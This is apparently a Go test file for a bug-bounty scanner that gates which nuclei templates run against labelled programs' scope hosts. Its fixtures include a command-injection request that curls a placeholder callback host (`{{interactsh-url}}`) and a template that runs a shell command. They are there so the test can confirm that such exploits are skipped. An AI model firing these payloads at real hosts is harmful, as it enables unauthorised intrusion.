package api

import (
	"testing"
	"time"

	"github.com/h0tak88r/AutoAR/internal/db"
)

// Valid minimal nuclei YAML fixtures (must parse — the unsafe screen fails
// closed on unparseable YAML).
const voVersionOnlyYAML = `id: cve-test-version
info:
  name: Test Version Detect
  severity: high
http:
  - method: GET
    path:
      - "{{BaseURL}}"
    matchers:
      - type: dsl
        dsl:
          - compare_versions(version, "< 8.4.27")
`

const voExploitYAML = `id: cve-test-exploit
info:
  name: Test Exploit
  severity: high
http:
  - raw:
      - |
        POST /run HTTP/1.1
        Host: {{Hostname}}

        cmd=curl http://{{interactsh-url}}
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"
`

const voUnsafeVersionYAML = `id: cve-test-unsafe
info:
  name: Test Unsafe
  severity: high
code:
  - engine:
      - sh
    source: id
http:
  - method: GET
    matchers:
      - type: dsl
        dsl:
          - compare_versions(version, "< 1.0")
`

func TestVersionOnlyBlockedForLabeled(t *testing.T) {
	cases := []struct {
		name string
		tpl  pdcpTemplate
		want bool
	}{
		{"high version-only → run", pdcpTemplate{Raw: voVersionOnlyYAML, Severity: "high"}, true},
		{"critical version-only → run", pdcpTemplate{Raw: voVersionOnlyYAML, Severity: "critical"}, true},
		{"info version-only → skip (severity)", pdcpTemplate{Raw: voVersionOnlyYAML, Severity: "info"}, false},
		{"medium version-only → skip (severity)", pdcpTemplate{Raw: voVersionOnlyYAML, Severity: "medium"}, false},
		{"high real exploit → skip (not version-only)", pdcpTemplate{Raw: voExploitYAML, Severity: "high"}, false},
		{"high unsafe version-only → skip (unsafe)", pdcpTemplate{Raw: voUnsafeVersionYAML, Severity: "high"}, false},
		{"empty → skip", pdcpTemplate{Raw: "", Severity: "high"}, false},
	}
	for _, tc := range cases {
		if got := versionOnlyBlockedForLabeled(tc.tpl); got != tc.want {
			t.Errorf("%s: versionOnlyBlockedForLabeled = %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestVersionOnlyLabeledPass(t *testing.T) {
	withTestSQLite(t)

	// A labeled program with concrete scope hosts, and an UNLABELED program whose
	// host must never be touched.
	if _, err := db.UpsertProgramIntel(db.ProgramIntel{
		Platform: "h1", Program: "ft", ProgramName: "Financial Times",
		Labels: []string{db.LabelAcceptsVersionOnly},
	}); err != nil {
		t.Fatalf("seed labeled intel: %v", err)
	}
	if _, _, err := db.RecordProgramScopeAssets("h1:ft", []string{"app-flags.ft.com", "app-flags-test.ft.com"}); err != nil {
		t.Fatalf("seed labeled scope: %v", err)
	}
	if _, _, err := db.RecordProgramScopeAssets("h1:other", []string{"secret.other.example"}); err != nil {
		t.Fatalf("seed other scope: %v", err)
	}

	done := make(chan targetedPassSpec, 4)
	orig := runTargetedPassFn
	t.Cleanup(func() { runTargetedPassFn = orig })
	runTargetedPassFn = func(s targetedPassSpec) targetedPassResult { done <- s; return targetedPassResult{Ran: true} }

	// Enabled by default (race pass on, no kill-switch): a version-only high
	// template launches a pass over exactly the labeled program's hosts.
	versionOnlyLabeledPass([]pdcpTemplate{{ID: "CVE-2026-109618", Raw: voVersionOnlyYAML, Severity: "high"}})

	select {
	case s := <-done:
		hostSet := map[string]bool{}
		for _, h := range s.Hosts {
			hostSet[h] = true
		}
		if !hostSet["app-flags.ft.com"] || !hostSet["app-flags-test.ft.com"] {
			t.Errorf("labeled program's hosts missing from pass: %v", s.Hosts)
		}
		if hostSet["secret.other.example"] {
			t.Errorf("UNLABELED program's host leaked into the pass: %v", s.Hosts)
		}
		if s.Raw != voVersionOnlyYAML {
			t.Errorf("pass did not carry the version-only template raw")
		}
		if s.CVE != "CVE-2026-109618" {
			t.Errorf("CVE not resolved onto the pass: %q", s.CVE)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("expected a targeted pass for the labeled program, got none")
	}

	// Kill-switch: VERSION_ONLY_LABELED_PASS=off → no pass launched.
	t.Setenv("VERSION_ONLY_LABELED_PASS", "off")
	versionOnlyLabeledPass([]pdcpTemplate{{ID: "CVE-2026-109618", Raw: voVersionOnlyYAML, Severity: "high"}})
	select {
	case s := <-done:
		t.Errorf("kill-switch off should suppress the pass, but one launched: %+v", s)
	case <-time.After(500 * time.Millisecond):
		// expected: nothing
	}
}

func TestVersionOnlyLabeledPassNoLabeledPrograms(t *testing.T) {
	withTestSQLite(t)
	// A program WITH hosts but WITHOUT the label contributes nothing.
	if _, _, err := db.RecordProgramScopeAssets("h1:unlabeled", []string{"host.example"}); err != nil {
		t.Fatalf("seed: %v", err)
	}
	hosts, programs := versionOnlyLabeledScope()
	if len(hosts) != 0 || len(programs) != 0 {
		t.Errorf("no labeled programs should yield no hosts, got hosts=%v programs=%d", hosts, len(programs))
	}
}
